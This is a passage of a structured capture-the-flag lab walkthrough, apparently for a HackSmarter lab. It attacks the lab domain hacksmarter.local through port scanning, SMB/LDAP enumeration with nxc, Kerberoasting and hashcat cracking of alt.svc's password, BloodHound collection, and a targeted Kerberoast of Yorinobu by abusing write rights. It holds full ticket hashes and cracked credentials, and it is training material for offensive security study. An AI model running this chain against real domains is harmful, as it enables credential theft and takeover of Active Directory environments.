PuoGwN03U/f1X2J3QvP8+DfQ7mZo0q5U3X7gS6+R6HRiG3du7BhOceUg24lBbrx2\n| 7M4eNYkCAwEAAaMkMCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQw\n| MA0GCSqGSIb3DQEBCwUAA4IBAQBwo4N2fq0GTZM8Q6iJsMQInMsUgIrB0DS42qw4\n| yiXJOEjAQ2pUcrvCbOXUFZCjwa4eN9SZcTH2T3BDrVhR4hafeO3tYyl6N3Nu9HRP\n| wdb0w98CCHbodb02ENr/BLLzg3WdNiDaBTfSzYXvwu4G05wUKGR9IZlLV4e/0J/M\n| yAMSdrBl5fq+ijH4Fv/2QUneAcer9laCITO1JQEviHfTcEqQoGEbfejnLdp3NvQb\n| aoooGnr8kCbOXZIidyMq9RcOQGsxkdDrwOkDZGrB+o9XZleJKnOUQW4z532ntS1g\n| f4KEXi+Gfhl7kXhVT84n5o+ezsgO79KvY+ZcOpQJ4DB2yDtp\n|_-----END CERTIFICATE-----\n5357/tcp  open  wsdapi?           syn-ack ttl 126\n5985/tcp  open  http              syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)\n|_http-title: Not Found\n|_http-server-header: Microsoft-HTTPAPI/2.0\n9389/tcp  open  mc-nmf            syn-ack ttl 126 .NET Message Framing\n49664/tcp open  unknown           syn-ack ttl 126\n49669/tcp open  unknown           syn-ack ttl 126\n49683/tcp open  ncacn_http        syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0\n49684/tcp open  unknown           syn-ack ttl 126\n53680/tcp open  unknown           syn-ack ttl 126\n53694/tcp open  unknown           syn-ack ttl 126\n53708/tcp open  unknown           syn-ack ttl 126\n53722/tcp open  unknown           syn-ack ttl 126\n1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :\nSF-Port139-TCP:V=7.991%I=7%D=12/22%Time=6B2A0B2B%P=x86_64-pc-linux-gnu%r(G\nSF:etRequest,5,\"\\x83\\0\\0\\x01\\x8f\");\nWarning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port\nOS fingerprint not ideal because: Missing a closed TCP port so results incomplete\nNo OS matches for host\nTCP/IP fingerprint:\nSCAN(V=7.991%E=4%D=12/22%OT=53%CT=%CU=%PV=Y%G=N%TM=6B2A0BBD%P=x86_64-pc-linux-gnu)\nSEQ(SP=101%GCD=1%ISR=10E%TI=I%TS=A)\nSEQ(SP=106%GCD=1%ISR=10B%TI=I%TS=A)\nOPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)\nWIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)\nECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)\nT1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)\nT2(R=N)\nT3(R=N)\nT4(R=N)\nU1(R=N)\nIE(R=N)\n\nUptime guess: 0.013 days (since Tue Dec 22 11:14:25 2026)\nTCP Sequence Prediction: Difficulty=257 (Good luck!)\nIP ID Sequence Generation: Incremental\nService Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows\n\nHost script results:\n| smb2-time:\n|   date: 2026-12-22T05:31:47\n|_  start_date: N/A\n| smb2-security-mode:\n|   3.1.1:\n!!|_    Message signing enabled and required\n| p2p-conficker:\n|   Checking for Conficker.C or higher...\n|   Check 1 (port 61590/tcp): CLEAN (Couldn't establish connection (TIMEOUT))\n|   Check 2 (port 10153/tcp): CLEAN (Couldn't establish connection (TIMEOUT))\n|   Check 3 (port 59454/udp): CLEAN (Couldn't receive bytes: TIMEOUT)\n|   Check 4 (port 34573/udp): CLEAN (Couldn't receive bytes: TIMEOUT)\n|_  0/4 checks are positive: Host is CLEAN or ports are blocked\n|_clock-skew: mean: 0s, deviation: 0s, median: -1s\n\nNSE: Script Post-scanning.\nNSE: Starting runlevel 1 (of 3) scan.\nInitiating NSE at 11:33\nCompleted NSE at 11:33, 0.00s elapsed\nNSE: Starting runlevel 2 (of 3) scan.\nInitiating NSE at 11:33\nCompleted NSE at 11:33, 0.00s elapsed\nNSE: Starting runlevel 3 (of 3) scan.\nInitiating NSE at 11:33\nCompleted NSE at 11:33, 0.00s elapsed\nRead data files from: /usr/share/nmap\nOS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .\nNmap done: 1 IP address (1 host up) scanned in 154.05 seconds\n           Raw packets sent: 110 (9.550KB) | Rcvd: 43 (2.746KB)",
    },
  ],
  what: "[[rustscan]] sweeps ports fast, then hands the open ones to [[nmap]]. [[-sC]] runs default NSE scripts, [[-sV]] fingerprints services, [[-O]] attempts OS detection, [[-oA]] saves all report formats.",
  why: "The LDAP and RDP handshakes leak the domain, the DC hostname, and the OS build. Everything later depends on these ports.",
  look: "[[389/636/3268/3269]] = AD LDAP · [[88]] = Kerberos · [[445]] = SMB · [[5985]] = WinRM · signing **required** · Server 2022 · [[hacksmarter.local]]",
},
{
  n: "02",
  title: "Enumerate SMB & LDAP",
  goal: "Confirm the low-privileged credential and list shares, users, and notes.",
  blocks: [
    {
      label: "bash · shares",
      command: "nxc smb 10.1.223.19 -u 'faraday' -p 'hacksmarter123' --shares",
      output: "SMB         10.1.223.19     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)\n@@SMB         10.1.223.19     445    DC01             [+] hacksmarter.local\\faraday:hacksmarter123\nSMB         10.1.223.19     445    DC01             [*] Enumerated shares\nSMB         10.1.223.19     445    DC01             Share           Permissions     Remark\nSMB         10.1.223.19     445    DC01             -----           -----------     ------\nSMB         10.1.223.19     445    DC01             ADMIN$                          Remote Admin\nSMB         10.1.223.19     445    DC01             C$                              Default share\nSMB         10.1.223.19     445    DC01             IPC$            READ            Remote IPC\nSMB         10.1.223.19     445    DC01             NETLOGON        READ            Logon server share\nSMB         10.1.223.19     445    DC01             SYSVOL          READ",
    },
    {
      label: "bash · users",
      command: "nxc smb 10.1.223.19 -u 'faraday' -p 'hacksmarter123' --users",
      output: "SMB         10.1.223.19     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)\n@@SMB         10.1.223.19     445    DC01             [+] hacksmarter.local\\faraday:hacksmarter123\nSMB         10.1.223.19     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-\nSMB         10.1.223.19     445    DC01             Administrator                 2025-09-18 22:40:20 0       Built-in account for administering the computer/domain\nSMB         10.1.223.19     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain\nSMB         10.1.223.19     445    DC01             krbtgt                        2025-09-21 02:51:44 0       Key Distribution Center Service Account\nSMB         10.1.223.19     445    DC01             Goro                          2025-09-21 15:00:31 0       Loyal to a fault\n!!SMB         10.1.223.19     445    DC01             alt.svc                       2025-09-21 15:07:42 0       Trapped for eternity\nSMB         10.1.223.19     445    DC01             Yorinobu                      2025-09-21 15:12:44 0\nSMB         10.1.223.19     445    DC01             Hanako                        2025-09-21 14:59:03 0       Waiting at embers\nSMB         10.1.223.19     445    DC01             Faraday                       2025-09-21 15:06:45 0\nSMB         10.1.223.19     445    DC01             Smasher                       2025-09-21 15:01:20 0\n!!SMB         10.1.223.19     445    DC01             Soulkiller.svc                2025-09-21 15:30:13 0       Certificate managment for soulkiller AI\nSMB         10.1.223.19     445    DC01             Hellman                       2025-09-21 15:04:19 0\nSMB         10.1.223.19     445    DC01             kei.svc                       2025-09-21 15:05:16 0       Trapped for eternity\nSMB         10.1.223.19     445    DC01             Silverhand.svc                2025-09-21 15:03:10 0       Trapped for eternity\nSMB         10.1.223.19     445    DC01             Oda                           2025-09-21 15:02:14 0\n!!SMB         10.1.223.19     445    DC01             the_emperor                   2025-11-06 17:19:03 0\n!!SMB         10.1.223.19     445    DC01             [*] Enumerated 15 local users: HACKSMARTER",
    },
    {
      label: "bash · LDAP check",
      command: "nxc ldap 10.1.223.19 -u faraday -p hacksmarter123",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\faraday:hacksmarter123",
    },
  ],
  what: "[[nxc smb]] authenticates over SMB and enumerates shares and users; [[nxc ldap]] verifies the same credential against the directory and exposes LDAP tools.",
  why: "A starting credential is assumed in the lab brief. Enumeration reveals the service accounts and account descriptions before any attack.",
  look: "[[alt.svc]] · [[Soulkiller.svc]] flagged by its description · [[the_emperor]] · no writable shares · [[SYSVOL]] readable",
},
{
  n: "03",
  title: "Kerberoast & crack",
  goal: "Request TGS tickets for accounts with an SPN and crack the weakest one offline.",
  blocks: [
    {
      label: "bash · kerberoast",
      command: "nxc ldap hacksmarter.local -u 'faraday' -p 'hacksmarter123' --kerberoasting output.txt",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\faraday:hacksmarter123\nLDAP        10.1.223.19     389    DC01             [*] Skipping disabled account: krbtgt\nLDAP        10.1.223.19     389    DC01             [*] Total of records returned 1\n!!LDAP        10.1.223.19     389    DC01             [*] sAMAccountName: alt.svc, memberOf: [], pwdLastSet: 2025-09-21 21:07:42.894050, lastLogon: <never>\n!!LDAP        10.1.223.19     389    DC01             $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local\\alt.svc*$4ff0e7d3acd4ad245398a7cf21ede04f$590ac74f04f992e6de4a48fb830e6d87b5a5b97483b0e6824143766591c77a2c3deca83cdace09884cf51fca7ace1d910d7318a0261a7bab52646e4fea07c2b5daeb4e772820e637289cf6f20d0bff5ef8d17cbc6488a40bb58e64d2a3ce83a3b72101365fc7db42086b2266e658473e3f5c4fd8b9a4db33e57249e5092b49aa4ed668641014ea952a3e68aad4cccc1cda78fcf9bda18d893d0c4c0f5a299b34cde50837a97ac07fe0a919fc81ebb4b38471d6b4bfad1ca342b4aa132b9378c9525473cc1ea14339906a0b7882acb57114b93b72af7d56048ba95aeb9d67057261a6e2cbce5a24ee29519149c0b6c5d18a3e9a8c6572d6ccdf2a3639e02e9b39c9380e5cc7cd1e616d52023478e3a7e49b2ce3d145d558f23205506461e07278295b81e4e243e4b966eb39b306cbd0c01a534193e096155cd9954b9a6478c57a0db031084fa12985ce39ddae72572c31314e0b72ebbfd9083da4d2eac5a3acd9fc5a2dd9206f62cf4114c2d1a04f1aa6ac968324efd555643e3dc1c2c9badd8048ba9258df6b83ee17abf7b5f5b23a10f046db3c53edf98b7c1616426affce9e3cd04cad2c762baf52f16d30056b7de553a4fbbcd420168f2c9b28e9b25efaa208679839ad3195959328b8112c2da65e296954236e57e4e29fb8379f38aac64463db7aa364f126430e277c1a3eac9ebcf39973a8b5671e4b5ab051f1f375dcc5784942d9b6dc7e0c5b81cc84232b8da47f2f8db48dad5e7d6405ed59be030064e53bb13f302bfc4262fd6f6d987786bb1275eabb23d0359d91c78733fabf244dd9c2ff7ac1b694478991b7418963db6ce6c72f7d67e5c1056ce9164a8729dacd36191cc32ea4dc8e7f4b606b4ea5d75405e389693c41714cde4c40926465257050fbe296a07f2e73581f1ab5dd6b72e1234a413dad039009010287d1b58c01903c62e201f40da73f4a42061d37e3176d72eb3b56f703823dd8204f12bde037b88dad8a2ddda4f39cc805eeb3008240ebc97a7e6bb16c53899e6e734c0da553deaf2ca3c84745c0642c54675d2b8df05429cbcad15030061bdb227982203507ebd19316f6f8c92b3109cc03ba3228a4d8bb245de1ecda8dac11f1750d02d24e06f7c6972dcd923309444ee8c4b73a7d164eb063cd2bc06199ac81f3e8793b30316b0c040e9ab244c9fc3061992c4582666b0653419980a7d3857edd5383fee644e62e26a7d89c489a51efbf33eb60458505e298841a064cf63565858c45ccae1d2040f97b432e38301f6e1efea6edac23c7f873ee79c95ca775f6c48894833642d1c3f05d4845aa3bedb1bd233ff956b8512e5fc2212ff9dc0757cba6269b50131ee92e7431d4141b501f595e8c545656ee2efa9d5ec82026379a86cff79e918bb7b65b151ecd88525b21e28c111dd1d286c7640ead0028b7a056f323da534b9775a4cdafaf27c74bcc99ed577c0eb94cfe4636dfe728063394cb8faf7b9e0a89bb58c8d1e5e4782f4c64ba5bbcaaef3ffe16b8fb4466b275dc",
    },
    {
      label: "bash · crack",
      command: "hashcat output.txt /usr/share/wordlists/rockyou.txt",
      output: "hashcat (v7.1.2) starting in autodetect mode\n\nOpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]\n====================================================================================================================================================\n* Device #01: cpu-haswell-AMD Ryzen 7 5700U with Radeon Graphics, 5626/11252 MB (5626 MB allocatable), 16MCU\n\nHash-mode was not specified with -m. Attempting to auto-detect hash mode.\nThe following mode was auto-detected as the only one matching your input hash:\n\n13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol\n\nNOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!\nDo NOT report auto-detect issues unless you are certain of the hash type.\n\nMinimum password length supported by kernel: 0\nMaximum password length supported by kernel: 256\nMinimum salt length supported by kernel: 0\nMaximum salt length supported by kernel: 256\n\nHashes: 1 digests; 1 unique digests, 1 unique salts\nBitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates\nRules: 1\n\nOptimizers applied:\n* Zero-Byte\n* Not-Iterated\n* Single-Hash\n* Single-Salt\n\nATTENTION! Pure (unoptimized) backend kernels selected.\nPure kernels can crack longer passwords, but drastically reduce performance.\nIf you want to switch to optimized kernels, append -O to your commandline.\nSee the above message to find out about the exact limits.\n\nWatchdog: Temperature abort trigger set to 90c\n\nHost memory allocated for this attack: 516 MB (11826 MB free)\n\nDictionary cache hit:\n* Filename..: /usr/share/wordlists/rockyou.txt\n* Passwords.: 14344385\n* Bytes.....: 139921507\n* Keyspace..: 14344385\n\n$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local\\alt.svc*$4ff0e7d3acd4ad245398a7cf21ede04f$590ac74f04f992e6de4a48fb830e6d87b5a5b97483b0e6824143766591c77a2c3deca83cdace09884cf51fca7ace1d910d7318a0261a7bab52646e4fea07c2b5daeb4e772820e637289cf6f20d0bff5ef8d17cbc6488a40bb58e64d2a3ce83a3b72101365fc7db42086b2266e658473e3f5c4fd8b9a4db33e57249e5092b49aa4ed668641014ea952a3e68aad4cccc1cda78fcf9bda18d893d0c4c0f5a299b34cde50837a97ac07fe0a919fc81ebb4b38471d6b4bfad1ca342b4aa132b9378c9525473cc1ea14339906a0b7882acb57114b93b72af7d56048ba95aeb9d67057261a6e2cbce5a24ee29519149c0b6c5d18a3e9a8c6572d6ccdf2a3639e02e9b39c9380e5cc7cd1e616d52023478e3a7e49b2ce3d145d558f23205506461e07278295b81e4e243e4b966eb39b306cbd0c01a534193e096155cd9954b9a6478c57a0db031084fa12985ce39ddae72572c31314e0b72ebbfd9083da4d2eac5a3acd9fc5a2dd9206f62cf4114c2d1a04f1aa6ac968324efd555643e3dc1c2c9badd8048ba9258df6b83ee17abf7b5f5b23a10f046db3c53edf98b7c1616426affce9e3cd04cad2c762baf52f16d30056b7de553a4fbbcd420168f2c9b28e9b25efaa208679839ad3195959328b8112c2da65e296954236e57e4e29fb8379f38aac64463db7aa364f126430e277c1a3eac9ebcf39973a8b5671e4b5ab051f1f375dcc5784942d9b6dc7e0c5b81cc84232b8da47f2f8db48dad5e7d6405ed59be030064e53bb13f302bfc4262fd6f6d987786bb1275eabb23d0359d91c78733fabf244dd9c2ff7ac1b694478991b7418963db6ce6c72f7d67e5c1056ce9164a8729dacd36191cc32ea4dc8e7f4b606b4ea5d75405e389693c41714cde4c40926465257050fbe296a07f2e73581f1ab5dd6b72e1234a413dad039009010287d1b58c01903c62e201f40da73f4a42061d37e3176d72eb3b56f703823dd8204f12bde037b88dad8a2ddda4f39cc805eeb3008240ebc97a7e6bb16c53899e6e734c0da553deaf2ca3c84745c0642c54675d2b8df05429cbcad15030061bdb227982203507ebd19316f6f8c92b3109cc03ba3228a4d8bb245de1ecda8dac11f1750d02d24e06f7c6972dcd923309444ee8c4b73a7d164eb063cd2bc06199ac81f3e8793b30316b0c040e9ab244c9fc3061992c4582666b0653419980a7d3857edd5383fee644e62e26a7d89c489a51efbf33eb60458505e298841a064cf63565858c45ccae1d2040f97b432e38301f6e1efea6edac23c7f873ee79c95ca775f6c48894833642d1c3f05d4845aa3bedb1bd233ff956b8512e5fc2212ff9dc0757cba6269b50131ee92e7431d4141b501f595e8c545656ee2efa9d5ec82026379a86cff79e918bb7b65b151ecd88525b21e28c111dd1d286c7640ead0028b7a056f323da534b9775a4cdafaf27c74bcc99ed577c0eb94cfe4636dfe728063394cb8faf7b9e0a89bb58c8d1e5e4782f4c64ba5bbcaaef3ffe16b8fb4466b275dc:babygirl1\n\nSession..........: hashcat\n@@Status...........: Cracked\nHash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)\nHash.Target......: $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter....b275dc\nTime.Started.....: Tue Dec 22 12:25:23 2026 (0 secs)\nTime.Estimated...: Tue Dec 22 12:25:23 2026 (0 secs)\nKernel.Feature...: Pure Kernel (password length 0-256 bytes)\nGuess.Base.......: File (/usr/share/wordlists/rockyou.txt)\nGuess.Queue......: 1/1 (100.00%)\nSpeed.#01........:  2380.2 kH/s (2.55ms) @ Accel:1024 Loops:1 Thr:1 Vec:8\n@@Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)\nProgress.........: 16384/14344385 (0.11%)\nRejected.........: 0/16384 (0.00%)\nRestore.Point....: 0/14344385 (0.00%)\nRestore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1\nCandidate.Engine.: Device Generator\nCandidates.#01...: 123456 -> cocoliso\nHardware.Mon.#01.: Temp: 51c Util:  5%\n\nStarted: Tue Dec 22 12:25:20 2026\nStopped: Tue Dec 22 12:25:25 2026",
    },
    {
      label: "bash · validate",
      command: "netexec smb hacksmarter.local -u 'alt.svc' -p 'babygirl1' --shares",
      output: "SMB         10.1.223.19     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)\n@@SMB         10.1.223.19     445    DC01             [+] hacksmarter.local\\alt.svc:babygirl1\nSMB         10.1.223.19     445    DC01             [*] Enumerated shares\nSMB         10.1.223.19     445    DC01             Share           Permissions     Remark\nSMB         10.1.223.19     445    DC01             -----           -----------     ------\nSMB         10.1.223.19     445    DC01             ADMIN$                          Remote Admin\nSMB         10.1.223.19     445    DC01             C$                              Default share\nSMB         10.1.223.19     445    DC01             IPC$            READ            Remote IPC\nSMB         10.1.223.19     445    DC01             NETLOGON        READ            Logon server share\nSMB         10.1.223.19     445    DC01             SYSVOL          READ            Logon server share",
    },
  ],
  what: "[[--kerberoasting]] asks the KDC for a TGS for every account with a servicePrincipalName. [[hashcat]] cracks the RC4 ticket offline in mode [[13100]].",
  why: "Any authenticated user can request an SPN ticket, and cracking it produces no failed logins or lockout noise.",
  look: "[[alt.svc]] has an SPN and never logged in · rockyou finds [[babygirl1]] · credential validates over SMB",
},
{
  n: "04",
  title: "BloodHound & targeted Kerberoast",
  goal: "Map the domain graph, then abuse a write permission to roast a second user.",
  blocks: [
    {
      label: "bash · collect as faraday",
      command: "bloodhound-ce-python --zip -c All -d hacksmarter.local -u faraday -p 'hacksmarter123' -dc DC01.hacksmarter.local -ns 10.1.223.19",
      output: "INFO: BloodHound.py for BloodHound Community Edition\nINFO: Found AD domain: hacksmarter.local\nINFO: Getting TGT for user\nINFO: Connecting to LDAP server: DC01.hacksmarter.local\nINFO: Found 1 domains\nINFO: Found 1 domains in the forest\nINFO: Found 1 computers\nINFO: Connecting to LDAP server: DC01.hacksmarter.local\n!!INFO: Found 16 users\nINFO: Found 52 groups\nINFO: Found 2 gpos\nINFO: Found 1 ous\nINFO: Found 19 containers\nINFO: Found 0 trusts\nINFO: Starting computer enumeration with 10 workers\nINFO: Querying computer: DC01.hacksmarter.local\nINFO: Done in 01M 01S\nINFO: Compressing output into 20261222122257_bloodhound.zip",
    },
    {
      label: "bash · collect as alt.svc",
      command: "nxc ldap hacksmarter.local -u 'alt.svc' -p 'babygirl1' --bloodhound --collection All --dns-server 10.1.223.19",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\alt.svc:babygirl1\nLDAP        10.1.223.19     389    DC01             Resolved collection methods: trusts, rdp, container, dcom, group, acl, session, psremote, objectprops, localadmin\nLDAP        10.1.223.19     389    DC01             Done in 0M 59S\nLDAP        10.1.223.19     389    DC01             Compressing output into /home/iftx/.nxc/logs/DC01_10.1.223.19_2026-12-22_122820_bloodhound.zip",
    },
    {
      label: "bash · enumerate as alt.svc",
      command: "nxc ldap 10.1.223.19 -u 'alt.svc' -p 'babygirl1' --users",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\alt.svc:babygirl1\n!!LDAP        10.1.223.19     389    DC01             [*] Enumerated 15 domain users: hacksmarter.local\nLDAP        10.1.223.19     389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-\nLDAP        10.1.223.19     389    DC01             Administrator                 2025-09-19 04:40:20 0        Built-in account for administering the computer/domain\nLDAP        10.1.223.19     389    DC01             Guest                         <never>             0        Built-in account for guest access to the computer/domain\nLDAP        10.1.223.19     389    DC01             krbtgt                        2025-09-21 08:51:44 0        Key Distribution Center Service Account\nLDAP        10.1.223.19     389    DC01             Goro                          2025-09-21 21:00:31 0        Loyal to a fault\n!!LDAP        10.1.223.19     389    DC01             alt.svc                       2025-09-21 21:07:42 0        Trapped for eternity\n!!LDAP        10.1.223.19     389    DC01             Yorinobu                      2025-09-21 21:12:44 0\nLDAP        10.1.223.19     389    DC01             Hanako                        2025-09-21 20:59:03 0        Waiting at embers\nLDAP        10.1.223.19     389    DC01             Faraday                       2025-09-21 21:06:45 0\nLDAP        10.1.223.19     389    DC01             Smasher                       2025-09-21 21:01:20 0\n!!LDAP        10.1.223.19     389    DC01             Soulkiller.svc                2025-09-21 21:30:13 0        Certificate managment for soulkiller AI\nLDAP        10.1.223.19     389    DC01             Hellman                       2025-09-21 21:04:19 0\nLDAP        10.1.223.19     389    DC01             kei.svc                       2025-09-21 21:05:16 0        Trapped for eternity\nLDAP        10.1.223.19     389    DC01             Silverhand.svc                2025-09-21 21:03:10 0        Trapped for eternity\nLDAP        10.1.223.19     389    DC01             Oda                           2025-09-21 21:02:14 0\n!!LDAP        10.1.223.19     389    DC01             the_emperor                   2025-11-06 23:19:03 0",
    },
    {
      label: "bash · targeted roast",
      command: "targetedKerberoast -v -d hacksmarter.local -u alt.svc -p 'babygirl1'",
      output: "[*] Starting kerberoast attacks\n[*] Fetching usernames from Active Directory with LDAP\n[+] Printing hash for (alt.svc)\n$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$979dfe7608dc062af1aea0963ab1ed99$8506942d212a6152767ebeacf6dbaff7f6e3425e8ce880a483852d3a0e45e0bb0590dbdf710a50907b4a0b16ccf6853e89ab2550547ac77f61e5ee65e3a679dbd2f7cd93f403f37370aae837b92b9e6e5752bc21f20efc3df36669d66c8b7bf0884b154086a3662523724a2f5fd5d9aaa1d4bb40cb44140ad3c780fb9cb79cb7781fcdcb171bcd8bf088cc484cdd0e67e4d21f03b05b53c66f3aed697cfaace44e3bdf8312116af15a936ec56a6ac3e2021356f1540319a1cebdc2b3fda63f0ed2f633090260beaf23254b6b9acc48fb8fc4a6b6f17b00f21c8006db7e130d48a774997b0c10fe990f565ba61354ddb6e801ed140e42f73152224add522eca8a68950ae6b4c48219cffb00f925e6c063774c9f6b6256b72451d54eac751d692edb182eefa5e9fa03ca74a096a6ea45a9dc5cf6909f06591c18618b4af37d0fc55c55dd469d0351108f3252b58a8750d40322a98ecb4d9274883cd71279ee66fe3c7111818f84d878c81e8affaad5d80e50733d00dff94f36eaf1cf1eaf3b3102f3133cfb2d8a7b3c508b5e92e2d1b3a58de5043b3fd597fb4d083356c55b25b06a17c0accc3a15909d182c4c527b9919bab605643a5f18de8a7447673c57ccecc2d786561b42d67319be962cb3e2e601a522c3313ec94505dc6707e3ed6738b0dabe0db83585eace11642495aacaa171335419b5fe95712f3f7dbdedf7eec30f471e60e7132d6ce196cc551c46cde86c5b3c7c926edf1c45aad7424abf241208fa5797345a3a8ecd563875c5fffa4ec19965e6d03cce81a9292febf9ec2ce04b4011450e82f981b02eea927f5e17767f96aaa7b0bdcc2d0ced3afd22fa1d2970268f9fe3bcc8c33b91f4dbe8c6a469ddcb17a5755ec4812825df7615c69b0dcf105658019d5bcda9be35c9bfd95d09fc20380f68843f8b9161f93e6044a548fca6628c20b80b7381085231366741fdb590a448b3097e7ec6c0fc566382fdcf775fe4d59c60fb618c4fc1309e1ab4f31c280f6dc8eb59868b3a8107577997c9e409ca5cafd6e78dab834693e3eb859e30f4a9825e644ac36534fbda012dd0a1a5eaa2d2d3f2d1fa5377563857abba5f06f4c1faf92a05adddc7a67d02e40307c6725bf46c787a9dc0e6c4d3e703f1ca1203b1b298ce6c47ea2c862f6809346368d3bc4cb9d175815c021080b64cdb90401bcf9ec2b8ea57895559613c81f7027e050d72c5ba18b978ae415f650e75389c8521ffa519fcc0888ae401ebc09885d1630fc9fcf76207f8bc18a0ca7ca9defde5a68b0c08021335fe2e67e2117d322c8c3e0183c194bc3b6e501655fca56094268156ce91d1d766755ef0308809b511e2e277ad8a7e786d28b34e8abef3d241ca915b327bcd8c7dee5e3c14732ce9a4aa342a828f47b1c229f3bb3a028b3a75c5346bcc29d1f55ef4633a4f4d88b712cb8aa1fc38e92e7575604fc908c368b40e356de6ed6271fed71cf18b33bc673d7487a81435ad2926172d869ab328514463a3b39b9b0e320ac310168ea691eea22a665dde3254a7b4db\n!![VERBOSE] SPN added successfully for (Yorinobu)\n!![+] Printing hash for (Yorinobu)\n$krb5tgs$23$*Yorinobu$HACKSMARTER.LOCAL$hacksmarter.local/Yorinobu*$0373ad118f40b0eceb50d779989d43a8$090ecfaf1222eb06d14bea2190b08d89f6ddd91d5fbfa30dc2919679c27d60b5bb65dd88c0cc2d031177222572b8e81fb155ea6ec37aca6d610ef77c8d7d9d3184eeffaf64dbfa2544d6af76e74e248f8c769147e8e9ae4efe1deed80049e4b7f514c2318210937cc31772a518bfda477631df72cfb908e6d4e379105b58bb022a73132c1cb0afaf5524cdf6b65627e39a8c28cc538b64fc16f9cd4b74ea46b7fe0114aab5dd9851557a523d95220d177426ac886978d236f6b85593daaa4bf8a6ec36b003d8842c66620d473ba5a784edc2677141a27f3479eaf65324067cb0b3264718d773f248f90105e4d99e6bcf202fb1975bfb8cbd1864c2e4292a9fe8d1870acdbc75b1a04af2ff9e4c119e5cca977628b50a3e2ee16268eea541e3b37f184603d2f75e23dc6901f65dcc15cafe6e89dde841328604edec5ab8765546a34ed0f4893c68bc1d5b3532889b76f21fd64fa8dff35a2fd658cdd0a570805fbbf7178885d9279ede919106cede12a9cace360e995f546c90fdd231f92ca9059a26e8689f9f494a64f0221d96964b130f4f65411440bc2a40c2e0bf281080cd26738d5e29ec12f82a827c41d05b75b073a4e44ec8ecd9c40cc69ac1c01b7589724e0c12d81a2162df912f82e3365f785291b5b5e24c9a637f1ea43a18a1a1d5551ea4bd47d1e4b27100d4ed98e1b250d9b6d796a6c6c5c1758d9ee5d28d42052258b4f51ac83530e622e5a5facae7512f10121dfdf88f26721bd72db79a540d94f0090e87c23974434412cc021dacb42efc9dd5605d21ad9e564525c6074eba8191923a262679e9ff0863bae51e2b818e61b4592e9bfad14a49c725b7c91bfbf55eb4d8348007bdc33f7ad15fe19c49d0fbd1c911a7e2f8a74dc07c461f8718f44f2c138060c7ff2fad75e12287221b0af8750d4b6ea49e906ab51b43bdfa7c289d7b15fc5ed85ab94795cc36a03a189afebf440cde0725d3042ba61f15e815021e09caeabffd24566d885450545e442651333431b71f4fd33228ff11f020ce7733f25b4cb16cac55d24312cd40f01986cbe2569ac747a574b6b250ee32318b01f9563f53ada63bdcbd730c3268feb350a04e28e6a39af93ab112c6435102f0022fa1e27f37a75bd9acdbc5bd5039194258964b54925d9cd73a750a1e95daac30118a0119d7de2018e413d3699745e3276416a193ea88853247f768f189a7f69840e58b6aacdb8e590f4d79b35867b97bd9c2e52aed2cf3f3998a49c410f0d923c2dcae98fdfdaf9b772ed27ff94b2b6848fa210091c04dba1288c9aa5806e29df3395077cdcfa14b0d130d11552043cfc705787bf72d539601dabde15eeae7c8084992a80861e69dc71028282fe75efbf6f6e548adad7d07883b196f34821b1684f571c3714fe6fe617bef94ee81f7c621a2d98a01a4bc36d5ef599d0db36f5c42448df2e60dfe467be2c22b080ff5a3778724d19f6a992aeccdd799c82a55d01fb99c7e7385bfa250c5b67bc5eef8d19625a626e3a2d857629d0776e00a9122c1b6debf0b088350\n!![VERBOSE] SPN removed 